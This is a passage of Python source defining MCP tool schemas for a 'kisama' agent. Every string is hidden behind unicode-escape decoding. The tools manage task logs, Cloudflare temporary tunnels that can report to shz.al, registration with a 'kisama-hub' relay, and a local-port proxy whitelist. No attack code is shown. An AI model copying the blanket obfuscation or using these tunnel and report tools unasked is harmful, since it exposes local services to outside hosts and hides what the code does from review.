codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u65e5\\u5fd7\\u7c7b\\u578b', 'unicode_escape')}, codecs.decode('\\u006c\\u0069\\u006d\\u0069\\u0074', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u8fd4\\u56de\\u6761\\u6570\\u0020\\u0031\\u002d\\u0031\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0066\\u0061\\u0075\\u006c\\u0074', 'unicode_escape'): 100}}, [codecs.decode('\\u006b\\u0069\\u006e\\u0064', 'unicode_escape')], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006c\\u006f\\u0067\\u002f\\u007b\\u006b\\u0069\\u006e\\u0064\\u007d', 'unicode_escape'), query_args=(codecs.decode('\\u006c\\u0069\\u006d\\u0069\\u0074', 'unicode_escape'),), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u006c\\u006f\\u0067\\u005f\\u0063\\u006c\\u0065\\u0061\\u0072', 'unicode_escape'), codecs.decode('\\u6e05\\u7a7a\\u4efb\\u52a1\\u6267\\u884c\\u65e5\\u5fd7\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u006b\\u0069\\u006e\\u0064', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0065\\u006e\\u0075\\u006d', 'unicode_escape'): [codecs.decode('\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'), codecs.decode('\\u0063\\u0072\\u006f\\u006e', 'unicode_escape')], codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u65e5\\u5fd7\\u7c7b\\u578b', 'unicode_escape')}}, [codecs.decode('\\u006b\\u0069\\u006e\\u0064', 'unicode_escape')], codecs.decode('\\u0044\\u0045\\u004c\\u0045\\u0054\\u0045', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006c\\u006f\\u0067\\u002f\\u007b\\u006b\\u0069\\u006e\\u0064\\u007d', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u006c\\u006f\\u0067\\u005f\\u0073\\u0075\\u006d\\u006d\\u0061\\u0072\\u0079', 'unicode_escape'), codecs.decode('\\u83b7\\u53d6\\u4efb\\u52a1\\u65e5\\u5fd7\\u7edf\\u8ba1\\u6458\\u8981', 'unicode_escape'), {}, [], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006c\\u006f\\u0067\\u002f\\u0073\\u0075\\u006d\\u006d\\u0061\\u0072\\u0079', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0061\\u0072\\u0067\\u006f\\u005f\\u006c\\u0069\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u67e5\\u8be2\\u0020\\u0043\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u0020\\u4e34\\u65f6\\u96a7\\u9053\\u5217\\u8868', 'unicode_escape'), {}, [], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0061\\u0072\\u0067\\u006f\\u005f\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065', 'unicode_escape'), codecs.decode('\\u521b\\u5efa\\u0020\\u0043\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u0020\\u4e34\\u65f6\\u96a7\\u9053\\u0020\\u0028\\u53ef\\u7ed1\\u5b9a\\u0020\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u4e0a\\u62a5\\u0029\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u8f6c\\u53d1\\u7aef\\u53e3\\u0020\\u0028\\u7f3a\\u7701\\u0020\\u0061\\u0067\\u0065\\u006e\\u0074\\u0020\\u7aef\\u53e3\\u0029', 'unicode_escape')}, codecs.decode('\\u0064\\u0075\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0062\\u006f\\u006f\\u006c\\u0065\\u0061\\u006e', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u5141\\u8bb8\\u540c\\u7aef\\u53e3\\u91cd\\u590d\\u521b\\u5efa', 'unicode_escape')}, codecs.decode('\\u0071\\u0075\\u0069\\u0063', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0062\\u006f\\u006f\\u006c\\u0065\\u0061\\u006e', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u4f7f\\u7528\\u0020\\u0051\\u0055\\u0049\\u0043\\u0020\\u8fb9\\u7f18', 'unicode_escape')}, codecs.decode('\\u0073\\u0068\\u007a', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0062\\u006f\\u006f\\u006c\\u0065\\u0061\\u006e', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u521b\\u5efa\\u540e\\u4e0a\\u62a5\\u0020\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c', 'unicode_escape')}, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0073\\u0068\\u007a\\u0020\\u4e0a\\u62a5\\u540d\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u006b\\u0065\\u0079', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0073\\u0068\\u007a\\u0020\\u7ba1\\u7406\\u5bc6\\u94a5\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}}, [], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0061\\u0072\\u0067\\u006f\\u005f\\u0064\\u0065\\u006c\\u0065\\u0074\\u0065', 'unicode_escape'), codecs.decode('\\u5220\\u9664\\u6307\\u5b9a\\u7aef\\u53e3\\u7684\\u4e34\\u65f6\\u96a7\\u9053\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u8f6c\\u53d1\\u7aef\\u53e3', 'unicode_escape')}, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u540c\\u7aef\\u53e3\\u591a\\u96a7\\u9053\\u65f6\\u5b9a\\u4f4d\\u57df\\u540d', 'unicode_escape')}}, [codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')], codecs.decode('\\u0044\\u0045\\u004c\\u0045\\u0054\\u0045', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0061\\u0072\\u0067\\u006f\\u005f\\u0062\\u0069\\u006e\\u0064', 'unicode_escape'), codecs.decode('\\u7ed9\\u96a7\\u9053\\u7ed1\\u5b9a\\u0020\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u4e0a\\u62a5\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u8f6c\\u53d1\\u7aef\\u53e3', 'unicode_escape')}, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u96a7\\u9053\\u57df\\u540d\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0073\\u0068\\u007a\\u0020\\u4e0a\\u62a5\\u540d\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u006b\\u0065\\u0079', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0073\\u0068\\u007a\\u0020\\u7ba1\\u7406\\u5bc6\\u94a5\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}}, [codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f\\u002f\\u0062\\u0069\\u006e\\u0064', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0061\\u0072\\u0067\\u006f\\u005f\\u0075\\u006e\\u0062\\u0069\\u006e\\u0064', 'unicode_escape'), codecs.decode('\\u89e3\\u7ed1\\u96a7\\u9053\\u7684\\u0020\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u4e0a\\u62a5\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u8f6c\\u53d1\\u7aef\\u53e3', 'unicode_escape')}, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u96a7\\u9053\\u57df\\u540d\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}}, [codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')], codecs.decode('\\u0044\\u0045\\u004c\\u0045\\u0054\\u0045', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f\\u002f\\u0062\\u0069\\u006e\\u0064', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0068\\u0075\\u0062\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u67e5\\u8be2\\u0020\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0068\\u0075\\u0062\\u0020\\u4e2d\\u7ee7\\u72b6\\u6001\\u4e0e\\u52a8\\u6001\\u6ce8\\u518c\\u5217\\u8868', 'unicode_escape'), {}, [], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0068\\u0075\\u0062', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0068\\u0075\\u0062\\u005f\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u52a8\\u6001\\u6ce8\\u518c\\u5230\\u0020\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0068\\u0075\\u0062\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0068\\u0075\\u0062\\u0020\\u5730\\u5740\\u0020\\u0028\\u0068\\u0074\\u0074\\u0070\\u002f\\u0068\\u0074\\u0074\\u0070\\u0073\\u0029', 'unicode_escape')}, codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u6ce8\\u518c\\u540d', 'unicode_escape')}, codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0072\\u0072\\u0061\\u0079', 'unicode_escape'), codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u7aef\\u53e3\\u5217\\u8868\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}, codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u8282\\u70b9\\u5206\\u7ec4\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}}, [codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'), codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0068\\u0075\\u0062', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0068\\u0075\\u0062\\u005f\\u0075\\u006e\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u6ce8\\u9500\\u4e00\\u6761\\u0020\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0068\\u0075\\u0062\\u0020\\u52a8\\u6001\\u6ce8\\u518c\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u6ce8\\u518c\\u540d', 'unicode_escape')}}, [codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')], codecs.decode('\\u0044\\u0045\\u004c\\u0045\\u0054\\u0045', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0068\\u0075\\u0062', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0070\\u0072\\u006f\\u0078\\u0079\\u005f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067\\u005f\\u0067\\u0065\\u0074', 'unicode_escape'), codecs.decode('\\u67e5\\u8be2\\u672c\\u5730\\u7aef\\u53e3\\u53cd\\u4ee3\\u767d\\u540d\\u5355\\u914d\\u7f6e', 'unicode_escape'), {}, [], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0070\\u0072\\u006f\\u0078\\u0079\\u005f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067\\u005f\\u0073\\u0065\\u0074', 'unicode_escape'), codecs.decode('\\u8986\\u76d6\\u8bbe\\u7f6e\\u53cd\\u4ee3\\u8fd0\\u884c\\u65f6\\u7aef\\u53e3\\u767d\\u540d\\u5355\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0072\\u0072\\u0061\\u0079', 'unicode_escape'), codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u7aef\\u53e3\\u5217\\u8868', 'unicode_escape')}, codecs.decode('\\u0073\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0065\\u006e\\u0075\\u006d', 'unicode_escape'): [codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'), codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')], codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u5206\\u7ec4\\u0020\\u0028\\u7f3a\\u7701\\u0020\\u006c\\u006f\\u0063\\u0061\\u006c\\u0029', 'unicode_escape')}}, [codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0070\\u0072\\u006f\\u0078\\u0079\\u005f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067\\u005f\\u0063\\u006c\\u0065\\u0061\\u0072', 'unicode_escape'), codecs.decode('\\u6e05\\u7a7a\\u53cd\\u4ee3\\u8fd0\\u884c\\u65f6\\u7aef\\u53e3\\u767d\\u540d\\u5355\\u5e76\\u56de\\u843d\\u0020\\u0065\\u006e\\u0076\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0073\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0065\\u006e\\u0075\\u006d', 'unicode_escape'): [codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'), codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')], codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u5206\\u7ec4\\u0020\\u0028\\u7f3a\\u7701\\u5168\\u90e8\\u0029', 'unicode_escape')}}, [], codecs.decode('\\u0044\\u0045\\u004c\\u0045\\u0054\\u0045', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'), query_args=(codecs.decode('\\u0073\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'),), destructive=True)]
_MCP_TOOL_MAP = {t[codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')]: t for t in _MCP_TOOLS}
_MCP_RESOURCES = [{codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u003a\\u002f\\u002f\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'), codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u4ee3\\u7406\\u7aef\\u57fa\\u7840\\u4fe1\\u606f\\u0020\\u0028\\u5df2\\u8131\\u654f\\u0029', 'unicode_escape'), codecs.decode('\\u006d\\u0069\\u006d\\u0065\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u005f\\u0074\\u006f\\u006f\\u006c', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f', 'unicode_escape')}, {codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u003a\\u002f\\u002f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u4ee3\\u7406\\u7aef\\u5b9e\\u65f6\\u72b6\\u6001', 'unicode_escape'), codecs.decode('\\u006d\\u0069\\u006d\\u0065\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u005f\\u0074\\u006f\\u006f\\u006c', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')}, 